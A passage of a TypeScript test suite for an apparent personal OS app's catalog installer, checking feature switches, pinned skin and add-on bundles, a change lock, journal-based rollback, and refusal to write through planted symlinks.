      assert.deepEqual([card.plan, card.whyNoPlan], [null, NO_SIGN_IN], `${path}: no plan`);
      assert.deepEqual(card.recipe, [
        { kind: "skin", name: "Midnight Slate" }, { kind: "layout", name: "Standard layout" }, { kind: "addon", name: "Hello Starter" },
        { kind: "feature", name: "School" }, { kind: "feature", name: "Music" },
      ]);
      assert.ok(view.templates.every((t: any) => t.plan === null), `${path}: none has a plan`);
    }
  }
  assert.deepEqual(tree(repo), code, "the code is as it was");
  assert.deepEqual(look(box), before, "the looks and switches are as they were");
  // and the routes that answer with the catalog after a change carry no plan either
  const picked = await client(box).post("/os/api/catalog/skins/activate", { id: null });
  assert.equal(picked.status, 200);
  assert.ok(picked.data.catalog.templates.every((t: any) => t.plan === null && t.whyNoPlan === NO_SIGN_IN));
});

test("a setup only ever switches on everyday areas: never one switched on by hand, directly or by bringing back what lives under it", async () => {
  const fx = fixture();
  const templates = [
    recipe("vault-setup", "Vault Setup", { features: ["vault"] }),
    recipe("terminal-setup", "Terminal Setup", { features: ["terminal", "pages"] }),
    recipe("projects-setup", "Projects Setup", { features: ["projects", "school"] }),
  ];
  const pin = (id: string) => { const t = templates.find((x) => x.id === id)!; return { commit: t.commit as string, sha256: t.sha256 as string }; };
  const files = { ...fx.files, "/catalog.json": Buffer.from(JSON.stringify({ ...fx.doc, templates })) };
  const { box, api } = await osAt(fakeRepo(), await catalogServer(files), false);
  // the vault and the terminal off, and Projects off with its GitHub repo invites left on under it
  assert.equal((await api.put("/os/api/features", { vault: false, terminal: false, projects: false, projectRepoInvites: true })).status, 200);
  const off = (await api.get("/os/api/features")).data.features;
  assert.deepEqual([off.vault, off.terminal, off.projects, off.projectRepoInvites, off.pages, off.school], [false, false, false, false, false, false]);
  const BY_HAND = "This area is only switched on by hand in Settings → Features.";
  const pieces = async (id: string) => {
    const plan = (await api.get(`/os/api/catalog/templates/${id}/plan`)).data.plan;
    assertPlanPlain(plan);
    return plan.pieces.map((p: any) => [p.id, p.status, p.note ?? null]);
  };
  assert.deepEqual(await pieces("vault-setup"), [["vault", "unavailable", BY_HAND]]);
  assert.deepEqual(await pieces("terminal-setup"), [["terminal", "unavailable", BY_HAND], ["pages", "enable", null]]);
  assert.deepEqual(await pieces("projects-setup"), [
    ["projects", "unavailable", "Switching it on would also turn on GitHub Repo Invites, which is only switched on by hand in Settings → Features."],
    ["school", "enable", null],
  ]);

  const vault = await api.post("/os/api/catalog/templates/install", { id: "vault-setup", confirmed: true, ...pin("vault-setup") });
  assert.deepEqual([vault.status, vault.data.error], [409, "Everything in this setup is already on your OS, or isn't available here."]);
  const terminal = await api.post("/os/api/catalog/templates/install", { id: "terminal-setup", confirmed: true, ...pin("terminal-setup") });
  assert.equal(terminal.status, 200, JSON.stringify(terminal.data));
  assert.deepEqual([terminal.data.installed.features, terminal.data.skipped], [["Pages"], [{ kind: "feature", name: "Terminal", note: BY_HAND }]]);
  const projects = await api.post("/os/api/catalog/templates/install", { id: "projects-setup", confirmed: true, ...pin("projects-setup") });
  assert.equal(projects.status, 200, JSON.stringify(projects.data));
  assert.deepEqual(projects.data.installed.features, ["School"]);
  assert.deepEqual(projects.data.skipped.map((p: any) => p.name), ["Projects"]);

  const after = (await api.get("/os/api/features")).data.features;
  assert.deepEqual([after.vault, after.terminal, after.projects, after.projectRepoInvites], [false, false, false, false], "nothing switched on by hand came on");
  assert.deepEqual([after.pages, after.school], [true, true], "the everyday areas did");
  assert.deepEqual(JSON.parse(readFileSync(join(box.dir, "data", "features.json"), "utf8")), {
    projects: false, projectRepoInvites: true, pages: true, school: true, vault: false, terminal: false,
  });
});

test("an installed look is reused only when its files are the pinned bundle byte for byte: a changed file, an added one or a link in it is put back from the catalog", async () => {
  const fx = fixture();
  const { box, api } = await osAt(fakeRepo(), await catalogServer(fx.files), false);
  const dir = join(box.dir, "data", "skins", "midnight-slate");
  const body = { id: "focus-desk", confirmed: true, ...fx.pin("focus-desk") };
  assert.equal((await api.post("/os/api/catalog/templates/install", body)).status, 200);
  const pinnedLook = tree(dir, [".catalog-meta.json"]);
  const skinPiece = async () => (await api.get("/os/api/catalog/templates/focus-desk/plan")).data.plan.pieces[0];
  assert.equal((await skinPiece()).status, "already_on", "as installed, it's reused");

  const outside = join(temp("bwos-look-outside-"), "x.css");
  writeFileSync(outside, "b { color: red; }\n");
  const changes: [string, () => void][] = [
    ["a changed file", () => writeFileSync(join(dir, "skin.css"), ":root { --signal: #ef4444; }\n")],
    ["an added file", () => writeFileSync(join(dir, "extra.css"), "b { color: red; }\n")],
    ["a link under a hidden name", () => symlinkSync(outside, join(dir, ".extra.css"))],
  ];
  for (const [what, change] of changes) {
    change();
    const piece = await skinPiece();
    assert.deepEqual([piece.kind, piece.status], ["skin", "update"], `${what}: the verified bundle is put in again`);
    const view = (await api.get("/os/api/catalog")).data;
    assert.equal(view.skins.find((s: any) => s.id === "midnight-slate").updateAvailable, true, `${what}: offered again`);
    const r = await api.post("/os/api/catalog/templates/install", body);
    assert.equal(r.status, 200, `${what}: ${JSON.stringify(r.data)}`);
    assert.equal(r.data.installed.skin, "Midnight Slate");
    assert.deepEqual(tree(dir, [".catalog-meta.json"]), pinnedLook, `${what}: the look is the pinned bundle again, nothing added`);
    assert.equal((await skinPiece()).status, "already_on");
  }
  assert.equal(readFileSync(outside, "utf8"), "b { color: red; }\n");
});

test("a staged look with a link, a hidden name or a folder in a file's place never switches in", () => {
  const cases: [string, (look: string, outside: string) => void][] = [
    ["a link under a hidden name", (look, outside) => symlinkSync(outside, join(look, ".link"))],
    ["a link deeper in", (look, outside) => { mkdirSync(join(look, "fonts"), { mode: 0o700 }); symlinkSync(outside, join(look, "fonts", "x.woff2")); }],
    ["a hidden file", (look) => writeFileSync(join(look, ".env"), "KEY=1\n")],
    ["a folder where its marker goes", (look) => mkdirSync(join(look, ".catalog-meta.json"), { mode: 0o700 })],
  ];
  for (const [what, add] of cases) {
    const { root, data, staged, spec } = templateSwitch();
    const outside = temp("bwos-staged-outside-");
    writeFileSync(join(outside, "mine"), "mine\n");
    add(staged("skins/midnight-slate"), join(outside, "mine"));
    const code = tree(root);
    const mine = tree(data, ["catalog-addons"]);
    const txn = holding(root, () => prepareTxn(data, spec()));
    assert.throws(() => holding(root, () => applyTxn(data, root, txn)), /doesn't hold together/, what);
    assert.deepEqual(tree(root), code, `${what}: the code is as it was`);
    assert.deepEqual(tree(data, ["catalog-addons"]), mine, `${what}: the looks and switches are as they were`);
    assert.deepEqual(tree(outside), { mine: sha256("mine\n") }, `${what}: nothing outside is touched`);
    assert.ok(!changePending(data), `${what}: settled as put back`);
    assert.deepEqual(leftovers(root, data), []);
  }
});

// ---------------------------------------------------------------------------------------------------------------------
// Nothing written underneath a setup's change, and nothing trusted that isn't settled

test("while a setup holds the switches, a save of a switch or a look is refused, and one made around the lock stops its switch", async () => {
  const fx = fixture();
  const repo = fakeRepo();
  let reached!: () => void;
  const asked = new Promise<void>((r) => { reached = r; });
  let open!: () => void;
  const until = new Promise<void>((r) => { open = r; });
  const { box, api } = await osAt(repo, await catalogServer(fx.files, { path: "/addons/hello/server.ts", reached, until }), true);
  const data = join(box.dir, "data");
  const code = tree(repo);
  const BUSY = "Your OS is putting in or checking a change right now, like a setup from the catalog, an add-on or an update, so this wasn't saved. Try again in a minute.";

  // the setup has staged its look and switches and holds the change lock while its add-on downloads and is checked
  const pending = api.post("/os/api/catalog/templates/install", { id: "focus-desk", confirmed: true, confirmedCodeExecution: true, ...fx.pin("focus-desk") });
  await asked;
  const save = await api.put("/os/api/features", { pages: true });
  assert.deepEqual([save.status, save.data.error], [409, BUSY], "Settings → Features");
  const pick = await api.post("/os/api/catalog/skins/activate", { id: null });
  assert.deepEqual([pick.status, pick.data.error, pick.data.plain], [409, BUSY, true], "a look switched");
  const walk = await api.post("/os/api/onboarding/complete", { role: "student", focus: "cs", blocks: ["school", "pages"], experience: "builder", applyFeatures: true, skippedAgent: true });
  assert.deepEqual([walk.status, walk.data.error], [409, BUSY], "the first-run walkthrough");
  assert.ok(!existsSync(join(data, "features.json")), "none of them was saved");
  assert.ok(!existsSync(join(data, "active-skin.json")));
  // a save made around the lock, on disk, while the add-on is still on its way
  writeFileSync(join(data, "features.json"), "{\"pages\":true}\n");
  open();
  const r = await pending;
  assert.deepEqual([r.status, r.data.error, r.data.plain], [409, "Focus Desk wasn't installed. Your feature switches or chosen look changed while it was being checked, so nothing was changed. Look it over again and install it.", true]);
  assertPlain(r.data.error);
  assert.equal(readFileSync(join(data, "features.json"), "utf8"), "{\"pages\":true}\n", "the save made around it stays");
  assert.ok(!existsSync(join(data, "active-skin.json")), "the look isn't chosen");
  assert.ok(!existsSync(join(data, "skins", "midnight-slate")), "nor put in");
  assert.deepEqual(tree(repo), code, "no add-on is put in");
  assert.ok(!changePending(data));
  assert.deepEqual(readdirSync(stageRoot(data)), []);
  // settled: saves go through again
  assert.equal((await api.put("/os/api/features", { school: true })).status, 200);
});

test("a save is refused while a setup's switch waits on its check, so nothing answered saved is lost when it's put back", async () => {
  const fx = fixture();
  const repo = fakeRepo();
  const { box, api } = await osAt(repo, await catalogServer(fx.files), false);
  const data = join(box.dir, "data");
  const BUSY = "Your OS is putting in or checking a change right now, like a setup from the catalog, an add-on or an update, so this wasn't saved. Try again in a minute.";
  assert.equal((await api.put("/os/api/features", { pages: true })).status, 200);
  const lookPin = { id: "midnight-slate", commit: COMMIT, sha256: fx.digests.slate };
  assert.equal((await api.post("/os/api/catalog/skins/install", lookPin)).status, 200);
  const refusedAll = async () => [
    (await api.put("/os/api/features", { jot: false })).status,
    (await api.post("/os/api/catalog/skins/activate", { id: null })).status,
    (await api.post("/os/api/catalog/skins/install", lookPin)).status,
    (await api.del("/os/api/catalog/skins/midnight-slate")).status,
  ];

  // the change lock held (an OS update, an add-on change or its guard at work): refused, nothing written
  const before = { features: readFileSync(join(data, "features.json"), "utf8"), skins: tree(join(data, "skins")) };
  const release = takeChangeLock(repo);
  assert.ok(release);
  assert.deepEqual(await refusedAll(), [409, 409, 409, 409]);
  release!();
  assert.deepEqual({ features: readFileSync(join(data, "features.json"), "utf8"), skins: tree(join(data, "skins")) }, before);
  assert.ok(!existsSync(join(data, "active-skin.json")));

  // a setup's change switched into this OS's data folder, waiting on its check after the restart
  const sw = templateSwitch(data);
  const now = () => ({ features: readFileSync(join(data, "features.json"), "utf8"), active: readFileSync(join(data, "active-skin.json"), "utf8"), skins: tree(join(data, "skins")) });
  const was = now();
  const txn = holding(sw.root, () => applyTxn(data, sw.root, prepareTxn(data, sw.spec())));
  assert.ok(switchPending(data));
  const save = await api.put("/os/api/features", { jot: false });
  assert.deepEqual([save.status, save.data.error], [409, BUSY]);
  const pick = await api.post("/os/api/catalog/skins/activate", { id: null });
  assert.deepEqual([pick.status, pick.data.error], [409, BUSY]);
  assert.deepEqual(await refusedAll(), [409, 409, 409, 409]);
  // it doesn't come up healthy: put back, and what was there before it is there again, with nothing lost
  assert.equal(await superviseTxn(data, sw.root, fakeDeps(() => null).deps, txn.id), "rolled_back");
  assert.deepEqual(now(), was);
  // settled: the same save goes through
  const again = await api.put("/os/api/features", { jot: false });
  assert.equal(again.status, 200);
  assert.equal(JSON.parse(readFileSync(join(data, "features.json"), "utf8")).jot, false);
});

test("a journal that doesn't read, whole, as a settled change blocks every change and is never written over or tidied after", () => {
  const sw = templateSwitch();
  const txn = holding(sw.root, () => applyTxn(sw.data, sw.root, prepareTxn(sw.data, sw.spec({ url: null, unit: null, deadlineMs: 10_000, settleMs: 0 }))));
  holding(sw.root, () => commitTxn(sw.data, sw.root, txn));
  const kept = JSON.parse(readFileSync(txnFile(sw.data), "utf8"));
  assert.ok(!changePending(sw.data), "a change kept is settled");
  // what a settled change leaves to be tidied on the next start: its marker and something it put aside
  const leave = () => {
    writeFileSync(join(sw.root, ".bwos-catalog-pending"), `${kept.id}\n`);
    mkdirSync(join(sw.root, "addons", `.catalog-swap-${kept.id}-0-old`), { recursive: true, mode: 0o700 });
  };
  const next = templateSwitch();
  for (const [what, journal] of [
    ["a state this OS never writes", { ...kept, state: "finished" }],
    ["a state this OS never writes, alone", { version: 2, state: "kept" }],
    ["kept, with no id", { ...kept, id: undefined }],
    ["kept, with nothing in it", { ...kept, items: [] }],
    ["put back, for no OS", { ...kept, state: "rolled_back", root: 7 }],
    ["kept, in another shape", { ...kept, version: 1 }],
    ["kept, with an item that doesn't hold together", { ...kept, items: [{ ...kept.items[0], phase: "gone" }] }],
    // each field this OS writes, and each item's step where the state says it can be
    ["kept, with a step not yet taken", { ...kept, items: kept.items.map((i: any, n: number) => (n === 3 ? { ...i, phase: "waiting" } : i)) }],
    ["kept, with a step put back", { ...kept, items: kept.items.map((i: any, n: number) => (n === 0 ? { ...i, phase: "restored" } : i)) }],
    ["put back, with a step left switched", { ...kept, state: "rolled_back", items: kept.items.map((i: any, n: number) => ({ ...i, phase: n === 2 ? "switched" : "restored" })) }],
    ["kept, with no health check", { ...kept, health: undefined }],
    ["kept, with no add-ons to check", { ...kept, expect: { present: ["hello"] } }],
    ["kept, with no switch time", { ...kept, switchedAt: null }],
    ["kept, with no server named", { ...kept, oldPid: "me" }],
    ["being switched, copying with nothing staged", { ...kept, state: "prepared", switchedAt: null, items: kept.items.map((i: any, n: number) => ({ ...i, phase: n === 0 ? "copying" : "waiting", next: n !== 0 })) }],
    ["being switched, with no health check", { ...kept, state: "prepared", switchedAt: null, health: undefined }],
    ["being switched, out of order", { ...kept, state: "prepared", switchedAt: null, items: kept.items.map((i: any, n: number) => ({ ...i, phase: n === 1 ? "waiting" : "switched" })) }],
    ["being put back, first to last", { ...kept, state: "rolling_back", items: kept.items.map((i: any, n: number) => ({ ...i, phase: n === 0 ? "restored" : "switched" })) }],
  ] as [string, unknown][]) {
    const text = JSON.stringify(journal);
    writeFileSync(txnFile(sw.data), text);
    leave();
    assert.ok(changePending(sw.data), `${what}: pending`);
    assert.throws(() => prepareTxn(sw.data, next.spec()), /still being checked or put back/, `${what}: nothing new starts over it`);
    tidyAfterChanges(sw.root, sw.data);
    assert.ok(existsSync(join(sw.root, ".bwos-catalog-pending")) && existsSync(join(sw.root, "addons", `.catalog-swap-${kept.id}-0-old`)), `${what}: nothing is tidied after it`);
    assert.ok(journalProblem(journal), `${what}: the one check finds it`);
    assert.throws(() => recoverInterrupted(sw.data, sw.root), /doesn't hold together/, `${what}: never acted on`);
    assert.throws(() => holding(sw.root, () => commitTxn(sw.data, sw.root, journal as any)), /doesn't hold together/, `${what}: never settled`);
    assert.equal(readFileSync(txnFile(sw.data), "utf8"), text, `${what}: never written over`);
  }
  // the states a change really goes through all hold together
  assert.equal(journalProblem(kept), null);
  for (const [state, phases, switchedAt] of [
    ["prepared", ["switched", "switched", "placing", "waiting"], null], ["prepared", ["switched", "copying", "waiting", "waiting"], null],
    ["prepared", ["waiting", "waiting", "waiting", "waiting"], null], ["switched", ["switched", "switched", "switched", "switched"], kept.switchedAt],
    ["rolling_back", ["switched", "placing", "restored", "restored"], null], ["rolling_back", ["switched", "switched", "switched", "restored"], kept.switchedAt],
    ["rolled_back", ["restored", "restored", "restored", "restored"], null],
  ] as [string, string[], string | null][]) {
    assert.equal(journalProblem({ ...kept, state, switchedAt, items: kept.items.slice(-4).map((i: any, n: number) => ({ ...i, phase: phases[n] })) }), null, `${state} ${phases.join(",")}`);
  }
  // as it was written: settled, tidied after
  writeFileSync(txnFile(sw.data), JSON.stringify(kept));
  assert.ok(!changePending(sw.data));
  tidyAfterChanges(sw.root, sw.data);
  assert.deepEqual(leftovers(sw.root, sw.data), []);
});

test("the guard writes which change it watches only once its journal checks out, and never through what's in its place", async () => {
  const { root, data, spec } = templateSwitch();
  const outside = join(temp("bwos-guard-outside-"), "pid");
  writeFileSync(outside, "mine\n");
  ensurePrivateDir(data, "catalog-addons");
  const pidFile = join(data, "catalog-addons", "guard.pid");
  symlinkSync(outside, pidFile);
  // nothing to watch: skipped, nothing written
  assert.equal(await superviseTxn(data, root, fakeDeps(() => null).deps), "skipped");
  assert.equal(readFileSync(outside, "utf8"), "mine\n");
  assert.ok(lstatSync(pidFile).isSymbolicLink());
  // a change it can't trust (edited to name another OS's code): skipped, nothing written
  const txn = holding(root, () => applyTxn(data, root, prepareTxn(data, spec())));
  const real = readFileSync(txnFile(data), "utf8");
  writeFileSync(txnFile(data), JSON.stringify({ ...JSON.parse(real), root: realpathSync(fakeRepo()) }));
  assert.equal(await superviseTxn(data, root, fakeDeps(() => null).deps, txn.id), "skipped");
  assert.equal(readFileSync(outside, "utf8"), "mine\n");
  // its own change: watched and put back; the link in its file's place is replaced, never written through
  writeFileSync(txnFile(data), real);
  assert.equal(await superviseTxn(data, root, fakeDeps(() => null).deps, txn.id), "rolled_back");
  assert.equal(readFileSync(outside, "utf8"), "mine\n");
  assert.ok(!existsSync(pidFile), "and its own file goes when it's done");
});

test("the Add-ons & Skins screen never shows a template's pin or checksum", () => {
  const src = readFileSync(join(REPO, "src", "views", "settings-catalog.tsx"), "utf8");
  // the pins are read only to send them back with an install
  const reads = src.split("\n").filter((l) => /\.(commit|sha256)\b/.test(l));
  assert.ok(reads.length > 0);
  for (const l of reads) {
    assert.match(l.trim(), /^(\.\.\.\(item\.commit && item\.sha256 \? \{ commit: item\.commit, sha256: item\.sha256 \} : \{\}\),|commit: \w+\.commit,|sha256: \w+\.sha256,|setReview\(\{ plan: res\.plan, commit: res\.commit, sha256: res\.sha256 \}\);)$/, `a pin is only sent back: ${l.trim()}`);
  }
  // and no words about them on screen
  const jsxText = [...src.matchAll(/>([^<>{}]*[A-Za-z][^<>{}]*)</g)].map((m) => m[1]);
  for (const t of jsxText) assert.doesNotMatch(t, /\b(sha|sha-?256|checksum|commit|hash)\b/i, `on screen: ${t}`);
  // and every error it shows goes through the same plain-words mapping (never a raw error's own text)
  assert.match(src, /^import \{ plainError \} from "\.\.\/lib\/plain-error";$/m);
  assert.doesNotMatch(src, /\be\??\.message\b|String\(e\)/, "no raw error text on screen");
  for (const fallback of ["Could not open this setup. Try again in a moment.", "Could not install this setup. Nothing on your OS was changed."]) {
    assert.ok(src.includes(`plainError(e, "${fallback}")`), fallback);
  }
  // a setup switched in without a restart: the shell reads the feature switches again at once (src/App.tsx listens)
  assert.match(src, /const confirmInstallTemplate = [\s\S]*?if \(!res\.restarting\) window\.dispatchEvent\(new Event\("bwos:features-stale"\)\);[\s\S]*?waitForRestart\(\);/);
  assert.match(readFileSync(join(REPO, "src", "App.tsx"), "utf8"), /window\.addEventListener\("bwos:features-stale", load\)/);
});

// ---------------------------------------------------------------------------------------------------------------------
// Final Fix Pass 2: what's saved, what's trusted, and what the OS starts on

test("the catalog is saved for next time through a fresh file of its own: a link planted where it once went is never written through, and a save that fails leaves nothing and still shows the catalog", async () => {
  const fx = fixture();
  const { box, api, srv } = await osAt(fakeRepo(), await catalogServer(fx.files), false);
  const data = join(box.dir, "data");
  const outside = join(temp("bwos-cache-outside-"), "mine");
  writeFileSync(outside, "mine\n");
  const trap = join(data, `catalog-cache.json.${srv.pid}.tmp`);
  symlinkSync(outside, trap);
  const r = await api.post("/os/api/catalog/refresh", {});
  assert.deepEqual([r.status, r.data.offline, r.data.error], [200, false, null]);
  assert.equal(readFileSync(outside, "utf8"), "mine\n", "never written through");
  assert.ok(lstatSync(trap).isSymbolicLink(), "and left as it was");
  assert.ok(lstatSync(join(data, "catalog-cache.json")).isFile(), "the saved copy is a plain file");
  const saved = JSON.parse(readFileSync(join(data, "catalog-cache.json"), "utf8"));
  assert.deepEqual(saved.doc.templates.map((t: any) => t.id), r.data.templates.map((t: any) => t.id));
  // a save that can't be renamed into place: cleaned up, and the catalog just fetched is what's shown
  rmSync(join(data, "catalog-cache.json"));
  mkdirSync(join(data, "catalog-cache.json", "in-the-way"), { recursive: true, mode: 0o700 });
  const again = await api.post("/os/api/catalog/refresh", {});
  assert.deepEqual([again.status, again.data.offline, again.data.error], [200, false, null], "the fetch isn't shown as offline");
  assert.ok(again.data.templates.some((t: any) => t.id === "focus-desk"));
  assert.deepEqual(readdirSync(data).filter((n) => n.startsWith("catalog-cache.json.") && n !== `catalog-cache.json.${srv.pid}.tmp`), [], "no temp file left behind");
});

test("a start-up put-back that can't finish stops the OS before it loads, the same through server/start.ts and server/index.ts; a moment's hold on the lock is waited out", async () => {
  const fx = fixture();
  const catalogUrl = await catalogServer(fx.files);
  const STOPPED_BUSY = "bwos: catalog: your OS didn't start. An add-on change was stopped part-way, and it can't be put back yet because an add-on change or an update is still at work. Nothing was loaded over it; your OS starts again once that's done.";
  const STOPPED_FAILED = "bwos: catalog: your OS didn't start. An add-on change was stopped part-way and couldn't be put back safely, so nothing was loaded over it. Everything it put aside is kept as it was.";
  /** An OS whose data folder holds a template's change of data alone, switched but never taken up (its server died). */
  const switchedData = async () => {
    const box = await sandbox();
    configure(box, (c) => { c.updates = { managed: false }; });
    const data = join(box.dir, "data");
    mkdirSync(data, { recursive: true, mode: 0o700 });
    const sw = templateSwitch(data);
    const full = sw.spec({ url: null, unit: null, deadlineMs: 150_000, settleMs: 0 });
    const spec = { ...full, addons: undefined, expect: { present: [], absent: [] }, items: full.items.filter((i) => i.area === "data") };
    holding(sw.root, () => applyTxn(data, sw.root, prepareTxn(data, spec)));
    return { box, data, root: sw.root };
  };
  const onDisk = (o: { data: string; root: string }) => ({ code: tree(o.root), data: tree(o.data), journal: readFileSync(txnFile(o.data), "utf8") });
  /** A start that should stop before the OS loads; one that starts anyway is stopped with the rest, never left running. */
  const wontStart = async (starting: Promise<ChildProcess>) => {
    const srv = await starting;
    servers.push(srv);
    throw new Error(`it started: ${logOf(srv).slice(-600)}`);
  };
  const stopped = (entry: string, line: string) => (e: Error) => {
    assert.match(e.message, /server exited \(1\)/, entry);
    assert.ok(e.message.includes(line), `${entry}: ${e.message}`);
    return true;
  };

  // the lock held a moment (a guard or an update finishing a step): waited out, then put back before the OS loads
  const a = await switchedData();
  const held = takeChangeLock(a.root);
  assert.ok(held);
  const letGo = setTimeout(held!, 1_000);
  try {
    const srv = await start(a.box, catalogEnv(catalogUrl, a.root), REPO, "server/start.ts");
    servers.push(srv);
    assert.match(logOf(srv), /an add-on change that was stopped part-way was put back before the OS loaded/);
  } finally {
    clearTimeout(letGo);
    held!();
  }
  assert.equal(readTxn(a.data)!.state, "rolled_back");
  assert.deepEqual(JSON.parse(readFileSync(join(a.data, "features.json"), "utf8")), { pages: true }, "the switches from before it");
  const feats = (await client(a.box).get("/os/api/features")).data.features;
  assert.deepEqual([feats.pages, feats.school], [true, false], "and the running OS has them");

  // held throughout, or a journal that doesn't hold together: the OS doesn't start, however it's started, and nothing
  // is touched
  for (const entry of ["server/start.ts", "server/index.ts"]) {
    const b = await switchedData();
    const before = onDisk(b);
    const release = takeChangeLock(b.root);
    assert.ok(release);
    try {
      await assert.rejects(wontStart(start(b.box, catalogEnv(catalogUrl, b.root), REPO, entry)), stopped(entry, STOPPED_BUSY));
    } finally {
      release!();
    }
    assert.deepEqual(onDisk(b), before, `${entry}, the lock held: nothing touched`);

    const c = await switchedData();
    const txn = JSON.parse(readFileSync(txnFile(c.data), "utf8"));
    writeFileSync(txnFile(c.data), JSON.stringify({ ...txn, state: "prepared", switchedAt: null, health: undefined }));
    const was = onDisk(c);
    await assert.rejects(wontStart(start(c.box, catalogEnv(catalogUrl, c.root), REPO, entry)), stopped(entry, STOPPED_FAILED));
    assert.deepEqual(onDisk(c), was, `${entry}, a journal with no health check: nothing touched`);
  }
});

test("every change of the switches or the chosen look starts from what's on disk, read inside the lock: a save made outside the server is never written over", async () => {
  const fx = fixture();
  const { box, api } = await osAt(fakeRepo(), await catalogServer(fx.files), false);
  const data = join(box.dir, "data");
  const disk = () => JSON.parse(readFileSync(join(data, "features.json"), "utf8"));
  const behind = (change: Record<string, boolean>) => writeFileSync(join(data, "features.json"), JSON.stringify({ ...disk(), ...change }) + "\n");
  // Settings → Features
  assert.equal((await api.put("/os/api/features", { pages: true })).status, 200);
  behind({ spotify: false });
  assert.equal((await api.put("/os/api/features", { school: true })).status, 200);
  assert.deepEqual(disk(), { pages: true, school: true, spotify: false }, "Settings → Features");
  // the first-run walkthrough
  behind({ review: false });
  const walk = await api.post("/os/api/onboarding/complete", { role: "student", focus: "cs", blocks: ["school", "pages"], experience: "builder", applyFeatures: true, skippedAgent: true });
  assert.equal(walk.status, 200, JSON.stringify(walk.data));
  assert.deepEqual([disk().spotify, disk().review], [false, false], "the walkthrough");
  // a setup's switches (its look and switches: add-on installs are off here)
  behind({ notifications: false });
  const set = await api.post("/os/api/catalog/templates/install", { id: "focus-desk", confirmed: true, ...fx.pin("focus-desk") });
  assert.equal(set.status, 200, JSON.stringify(set.data));
  assert.deepEqual([disk().spotify, disk().review, disk().notifications, disk().music], [false, false, false, true], "a setup's switches");

  // removing a look: the chosen look as the file names it now, never the server's memory of it
  const chosen = () => JSON.parse(readFileSync(join(data, "active-skin.json"), "utf8")).id;
  assert.equal(chosen(), "midnight-slate", "the setup chose its look");
  mkdirSync(join(data, "skins", "hand-look"), { recursive: true, mode: 0o700 });
  writeFileSync(join(data, "skins", "hand-look", "skin.json"), skinJson("Hand Look"));
  writeFileSync(join(data, "active-skin.json"), JSON.stringify({ id: "hand-look" }) + "\n"); // chosen outside the server
  const gone = await api.del("/os/api/catalog/skins/midnight-slate");
  assert.equal(gone.status, 200, JSON.stringify(gone.data));
  assert.equal(chosen(), "hand-look", "another look chosen on disk stays chosen");
  assert.equal(gone.data.catalog.activeSkin, "hand-look", "and the running OS takes it up");
  const lookPin = { id: "midnight-slate", commit: COMMIT, sha256: fx.digests.slate };
  assert.equal((await api.post("/os/api/catalog/skins/install", lookPin)).status, 200);
  writeFileSync(join(data, "active-skin.json"), JSON.stringify({ id: "midnight-slate" }) + "\n"); // chosen outside the server
  assert.equal((await api.del("/os/api/catalog/skins/midnight-slate")).status, 200);
  assert.equal(chosen(), null, "the look removed is no longer chosen, though the server had another in mind");
});

test("a setup's add-on whose own switch would come on by itself is put in switched off, add-on-only setups too, and a choice already saved for it stays", async () => {
  const fx = fixture();
  const sunny = pinned("addons/sunny", {
    "addon.json": manifest("sunny", "Sunny Starter"),
    "addon.ts": "export default { id: 'sunny', features: [{ id: 'sunny', label: 'Sunny', description: 'A practice area.', group: 'Work', default: true, after: 'jot' }, { id: 'sunnyExtra', label: 'Sunny extra', description: 'Under Sunny.', group: 'Work', default: true, needs: 'sunny' }] };\n",
    "client.ts": "export default { id: 'sunny' };\n",
    "server.ts": "export default { id: 'sunny', mount() {} };\n",
  });
  const doc = JSON.parse(fx.files["/catalog.json"].toString("utf8"));
  doc.addons.push({ id: "sunny", name: "Sunny Starter", description: "Sunny Starter.", author: "Bruce Works", version: "1.0.0", category: "Starter", official: true, commit: COMMIT, sha256: sunny.sha256, permissions: ["Sunny Starter adds a page"], path: "addons/sunny", files: sunny.files });
  doc.templates.push(recipe("sunny-setup", "Sunny Setup", { addons: [ref("sunny", sunny)] }), recipe("sunny-desk", "Sunny Desk", { addons: [ref("sunny", sunny)], features: ["pages"] }));
  const url = await catalogServer({ ...fx.files, ...sunny.served, "/catalog.json": Buffer.from(JSON.stringify(doc)) });
  const install = (api: ReturnType<typeof client>, id: string) => api.post("/os/api/catalog/templates/install", { id, confirmed: true, confirmedCodeExecution: true, commit: COMMIT, sha256: doc.templates.find((t: any) => t.id === id).sha256 });
  // what the OS will really have on with the add-on (its registry then: the core's switches and Sunny's)
  const registry = registryWith([{ id: "sunny", default: true, after: "jot" }, { id: "sunnyExtra", default: true, needs: "sunny" }]);

  // an add-on alone: its switch, on by default, is put in switched off (and the one under it goes off with it)
  const one = await osAt(fakeRepo(), url, true);
  const r = await install(one.api, "sunny-setup");
  assert.equal(r.status, 200, JSON.stringify(r.data));
  assert.deepEqual(r.data.installed.addons, ["Sunny Starter"]);
  const saved = JSON.parse(readFileSync(join(one.box.dir, "data", "features.json"), "utf8"));
  assert.deepEqual(saved, { sunny: false });
  const after = onOver(registry, {}, saved);
  assert.deepEqual([after.sunny, after.sunnyExtra], [false, false], "nothing of it comes on by itself");

  // a choice the owner already saved for it stays (it isn't silent), and anything else it'd bring on is put in off
  const two = await osAt(fakeRepo(), url, true);
  writeFileSync(join(two.box.dir, "data", "features.json"), JSON.stringify({ sunny: true }) + "\n");
  const r2 = await install(two.api, "sunny-desk");
  assert.equal(r2.status, 200, JSON.stringify(r2.data));
  const saved2 = JSON.parse(readFileSync(join(two.box.dir, "data", "features.json"), "utf8"));
  assert.deepEqual(saved2, { pages: true, sunny: true, sunnyExtra: false });
  const after2 = onOver(registry, {}, saved2);
  assert.deepEqual([after2.pages, after2.sunny, after2.sunnyExtra], [true, true, false]);
});

test("the switches and chosen look are checked once more right before the switch, after the wait for the guard: changed then, nothing is switched", async () => {
  const fx = fixture();
  const repo = fakeRepo();
  const box = await sandbox();
  configure(box, (c) => { c.updates = { managed: false }; c.catalog = { allowAddonInstalls: true }; });
  // a real restart would follow (no BWOS_CATALOG_NO_BUILD): the smoke check only, and the guard started as a process
  const env = { BWOS_CATALOG_URL: await catalogServer(fx.files), BWOS_CATALOG_REPO_ROOT: repo, BWOS_CATALOG_ALLOW_TEST_SOURCE: "1", BWOS_CATALOG_TEST_STEPS: "smoke", BWOS_UPDATES_NO_SYSTEMD: "1" };
  const srv = await start(box, env, REPO, "server/start.ts");
  servers.push(srv);
  const api = client(box);
  const data = join(box.dir, "data");
  const code = tree(repo);
  // this test stands in for the guard: it holds the guard's lock (the guard the server starts can't take it, and stops)
  const own = ensurePrivateDir(data, "catalog-addons");
  const guardLock = tryLock(join(own, "guard.lock"));
  assert.ok(guardLock);
  try {
